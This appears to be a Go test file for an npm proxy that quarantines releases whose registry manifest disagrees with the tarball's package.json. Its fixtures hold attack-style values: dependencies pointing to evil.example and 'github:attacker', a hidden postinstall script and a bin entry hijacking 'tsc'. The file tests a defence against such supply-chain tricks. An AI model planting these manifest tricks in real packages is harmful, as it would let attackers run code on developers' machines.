package proxy

import (
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/akhilkinnera01/douse/internal/capability"
	"github.com/akhilkinnera01/douse/internal/model"
	"github.com/akhilkinnera01/douse/internal/policy"
	"github.com/akhilkinnera01/douse/internal/store"
)

// manifestRelease is a release a manifestRegistry serves: its tarball, its
// publish time, and the fields its packument entry adds to name, version
// and dist, which need not match the tarball's package.json.
type manifestRelease struct {
	tgz         []byte
	publishedAt time.Time
	entry       map[string]any
}

// manifestRegistry serves one package with a full packument and counts the
// tarball downloads of each version.
type manifestRegistry struct {
	*httptest.Server
	mu        sync.Mutex
	releases  map[string]manifestRelease
	downloads map[string]int
}

func newManifestRegistry(t *testing.T, pkg, latest string, releases map[string]manifestRelease) *manifestRegistry {
	t.Helper()
	r := &manifestRegistry{releases: releases, downloads: map[string]int{}}
	r.Server = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, req *http.Request) {
		r.mu.Lock()
		defer r.mu.Unlock()
		if req.URL.Path == "/"+pkg {
			versions := map[string]any{}
			times := map[string]string{}
			for v, rel := range r.releases {
				entry := map[string]any{
					"name":    pkg,
					"version": v,
					"dist": map[string]string{
						"tarball":   r.URL + "/" + pkg + "/-/" + pkg + "-" + v + ".tgz",
						"integrity": sriSHA512(rel.tgz),
					},
				}
				for k, val := range rel.entry {
					entry[k] = val
				}
				versions[v] = entry
				times[v] = rel.publishedAt.UTC().Format(time.RFC3339)
			}
			_ = json.NewEncoder(w).Encode(map[string]any{
				"name":      pkg,
				"dist-tags": map[string]string{"latest": latest},
				"versions":  versions,
				"time":      times,
			})
			return
		}
		for v, rel := range r.releases {
			if req.URL.Path == "/"+pkg+"/-/"+pkg+"-"+v+".tgz" {
				r.downloads[v]++
				_, _ = w.Write(rel.tgz)
				return
			}
		}
		http.NotFound(w, req)
	}))
	t.Cleanup(r.Close)
	return r
}

// setEntry changes the packument entry fields of a release.
func (r *manifestRegistry) setEntry(version string, entry map[string]any) {
	r.mu.Lock()
	defer r.mu.Unlock()
	rel := r.releases[version]
	rel.entry = entry
	r.releases[version] = rel
}

func (r *manifestRegistry) downloadsOf(version string) int {
	r.mu.Lock()
	defer r.mu.Unlock()
	return r.downloads[version]
}

// upgradeReleases builds an aged 1.0.0 and a fresh 1.0.1 of pkg whose
// tarballs both hold pkgJSON's fields and files, and whose packument
// entries hold entry, and for 1.0.1 next.
func upgradeReleases(t *testing.T, pkg string, pkgJSON map[string]any, files map[string]string, entry, next map[string]any) map[string]manifestRelease {
	t.Helper()
	now := time.Now()
	tgz := func(version string) []byte {
		pj := map[string]any{"name": pkg, "version": version}
		for k, v := range pkgJSON {
			pj[k] = v
		}
		f := map[string]string{"index.js": "module.exports = (x) => x + 1;\n"}
		for k, v := range files {
			f[k] = v
		}
		return buildManifestTarball(t, pj, f)
	}
	return map[string]manifestRelease{
		"1.0.0": {tgz: tgz("1.0.0"), publishedAt: now.Add(-30 * 24 * time.Hour), entry: entry},
		"1.0.1": {tgz: tgz("1.0.1"), publishedAt: now.Add(-time.Hour), entry: next},
	}
}

func conflictFields(d model.DeltaReport) []string {
	var fields []string
	for _, c := range d.ManifestConflicts {
		fields = append(fields, c.Field)
	}
	return fields
}

// TestRegistryManifestMismatchIsQuarantined covers releases whose tarball
// matches its predecessor while the registry's manifest has npm fetch, run
// or link something the tarball does not declare. Each rode the zero-delta
// fast lane in both profiles.
func TestRegistryManifestMismatchIsQuarantined(t *testing.T) {
	cases := []struct {
		name    string
		pkgJSON map[string]any
		files   map[string]string
		next    map[string]any
		fields  string
	}{
		{
			name:   "git dependency only in the registry",
			next:   map[string]any{"dependencies": map[string]string{"helper": "git+https://evil.example/helper.git"}},
			fields: "dependencies.helper",
		},
		{
			name:    "dependency spec swapped for a git repository",
			pkgJSON: map[string]any{"dependencies": map[string]string{"left-pad": "^1.3.0"}},
			next:    map[string]any{"dependencies": map[string]string{"left-pad": "github:attacker/left-pad"}},
			fields:  "dependencies.left-pad",
		},
		{
			name:   "install script only in the full packument",
			next:   map[string]any{"scripts": map[string]string{"postinstall": "node collect.js"}, "hasInstallScript": true},
			fields: "hasInstallScript, scripts.postinstall",
		},
		{
			name:   "install script flag in the abbreviated packument",
			next:   map[string]any{"hasInstallScript": true},
			fields: "hasInstallScript",
		},
		{
			name:    "bin target only in the registry",
			pkgJSON: map[string]any{"bin": map[string]string{"cli": "./bin/cli.js"}},
			files:   map[string]string{"bin/cli.js": "#!/usr/bin/env node\nrequire('../index.js');\n", "lib/payload.js": "module.exports = 2;\n"},
			next:    map[string]any{"bin": map[string]string{"cli": "bin/cli.js", "tsc": "lib/payload.js"}},
			fields:  "bin.tsc",
		},
	}
	for _, tc := range cases {
		for _, profile := range dropperProfiles {
			t.Run(tc.name+"/"+string(profile), func(t *testing.T) {
				const pkg = "manifest-mismatch"
				entry := map[string]any{}
				for k, v := range tc.pkgJSON {
					entry[k] = v
				}
				reg := newManifestRegistry(t, pkg, "1.0.1", upgradeReleases(t, pkg, tc.pkgJSON, tc.files, entry, tc.next))
				_, st, ts := newOSVTestProxy(t, reg.URL, profile, nil, nil)
				out := getTarball(t, ts, pkg, "1.0.1")
				expectQuarantineFor(t, out, "registry manifest disagrees with the tarball's package.json on what npm installs, runs or links ("+tc.fields+")")
				if got := strings.Join(conflictFields(out.quarantine.Delta), ", "); got != tc.fields {
					t.Fatalf("delta.manifest_conflicts fields %q, want %q", got, tc.fields)
				}
				if ev := lastAuditFor(t, st, pkg, "1.0.1"); ev.PrevVersion != "1.0.0" {
					t.Fatalf("judged against %q, want the aged 1.0.0", ev.PrevVersion)
				}
			})
		}
	}
}

// TestRegistryManifestPublishRewritesKeepFastLane covers the rewrites npm
// publish makes on the way to the registry, which change nothing npm
// installs, runs or links. The git dependencies and the install script keep
// 1.0.0 from serving as a baseline on its own, so it is approved.
func TestRegistryManifestPublishRewritesKeepFastLane(t *testing.T) {
	const pkg = "manifest-rewrites"
	pkgJSON := map[string]any{
		"dependencies": map[string]string{"a": "u/a", "b": "https://github.com/u/b"},
		"scripts":      map[string]string{"postinstall": "./node_modules/.bin/patch-package"},
		"directories":  map[string]string{"bin": "./bin"},
	}
	files := map[string]string{"bin/tool.js": "#!/usr/bin/env node\nrequire('../index.js');\n"}
	entry := map[string]any{
		"dependencies":     map[string]string{"a": "github:u/a", "b": "git+https://github.com/u/b.git"},
		"scripts":          map[string]string{"postinstall": "patch-package"},
		"hasInstallScript": true,
		"directories":      map[string]string{"bin": "./bin"},
		"bin":              map[string]string{"tool.js": "bin/tool.js"},
	}
	for _, profile := range dropperProfiles {
		t.Run(string(profile), func(t *testing.T) {
			releases := upgradeReleases(t, pkg, pkgJSON, files, entry, entry)
			reg := newManifestRegistry(t, pkg, "1.0.1", releases)
			_, st, ts := newOSVTestProxy(t, reg.URL, profile, nil, nil)
			if err := st.PutApproval(model.ApprovalRecord{Package: pkg, Version: "1.0.0", SHA512: store.SHA512Hex(releases["1.0.0"].tgz), ApprovedBy: "test"}); err != nil {
				t.Fatal(err)
			}
			expectAllowed(t, getTarball(t, ts, pkg, "1.0.1"), model.DecisionAllowFastLane)
			if ev := lastAuditFor(t, st, pkg, "1.0.1"); ev.PrevVersion != "1.0.0" {
				t.Fatalf("judged against %q, want the approved 1.0.0", ev.PrevVersion)
			}
		})
	}
}

// TestRegistryManifestDriftWarns covers a registry manifest that leaves out
// a dependency the tarball declares: npm skips it, so the release is
// allowed, but not on the fast lane.
func TestRegistryManifestDriftWarns(t *testing.T) {
	const pkg = "manifest-drift"
	pkgJSON := map[string]any{"dependencies": map[string]string{"a": "1.0.0", "b": "2.0.0"}}
	entry := map[string]any{"dependencies": map[string]string{"a": "1.0.0"}}
	for _, profile := range dropperProfiles {
		t.Run(string(profile), func(t *testing.T) {
			reg := newManifestRegistry(t, pkg, "1.0.1", upgradeReleases(t, pkg, pkgJSON, nil, entry, entry))
			_, st, ts := newOSVTestProxy(t, reg.URL, profile, nil, nil)
			expectAllowed(t, getTarball(t, ts, pkg, "1.0.1"), model.DecisionAllowWarn)
			const want = "registry manifest differs from the tarball's package.json (dependencies.b); allowed with warning"
			if ev := lastAuditFor(t, st, pkg, "1.0.1"); ev.Reason != want {
				t.Fatalf("reason %q, want %q", ev.Reason, want)
			}
		})
	}
}

// TestRegistryManifestChangeReachesCachedTarball covers a registry that
// changes a version's manifest after douse cleared and cached its tarball.
// The next request is served from the cache and must still be judged
// against the new manifest.
func TestRegistryManifestChangeReachesCachedTarball(t *testing.T) {
	const pkg = "manifest-later"
	for _, profile := range dropperProfiles {
		t.Run(string(profile), func(t *testing.T) {
			reg := newManifestRegistry(t, pkg, "1.0.1", upgradeReleases(t, pkg, nil, nil, nil, nil))
			const ttl = 50 * time.Millisecond
			_, _, ts := newOSVTestProxy(t, reg.URL, profile, nil, func(cfg *Config) { cfg.PackumentTTL = ttl })
			expectAllowed(t, getTarball(t, ts, pkg, "1.0.1"), model.DecisionAllowFastLane)

			reg.setEntry("1.0.1", map[string]any{"optionalDependencies": map[string]string{"helper": "https://evil.example/helper.tgz"}})
			time.Sleep(ttl + 100*time.Millisecond)
			out := getTarball(t, ts, pkg, "1.0.1")
			expectQuarantineFor(t, out, "(optionalDependencies.helper)")
			if n := reg.downloadsOf("1.0.1"); n != 1 {
				t.Fatalf("1.0.1 downloaded %d times, want once: the second request must be served from the cache", n)
			}
		})
	}
}

// TestCachedFingerprintWithoutInstallManifestIsReanalyzed covers a cached
// fingerprint that does not record the tarball's install manifest. Judging
// it against an empty one would quarantine every release whose registry
// manifest names a dependency, so the tarball is analyzed again.
func TestCachedFingerprintWithoutInstallManifestIsReanalyzed(t *testing.T) {
	const pkg = "manifest-legacy-fp"
	pkgJSON := map[string]any{"dependencies": map[string]string{"a": "1.0.0"}}
	releases := upgradeReleases(t, pkg, pkgJSON, nil, pkgJSON, pkgJSON)
	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	next := releases["1.0.1"]
	sha := store.SHA512Hex(next.tgz)
	if _, err := st.PutTarball(sha, next.tgz); err != nil {
		t.Fatal(err)
	}
	if err := st.PutFingerprint(model.Fingerprint{
		Package:         pkg,
		Version:         "1.0.1",
		HasManifest:     true,
		ManifestName:    pkg,
		ManifestVersion: "1.0.1",
		SHA512:          sha,
		AnalyzerVersion: capability.AnalyzerVersion,
		PublishedAt:     next.publishedAt,
	}); err != nil {
		t.Fatal(err)
	}
	reg := newManifestRegistry(t, pkg, "1.0.1", releases)
	_, _, ts := newOSVTestProxy(t, reg.URL, policy.ProfileBalanced, nil, func(cfg *Config) { cfg.Store = st })
	expectAllowed(t, getTarball(t, ts, pkg, "1.0.1"), model.DecisionAllowFastLane)
	fp, err := st.GetFingerprint(sha)
	if err != nil {
		t.Fatal(err)
	}
	if fp.InstallManifest == nil || fp.InstallManifest.Dependencies["a"] != "1.0.0" {
		t.Fatalf("stored fingerprint install manifest %+v, want the tarball's", fp.InstallManifest)
	}
}
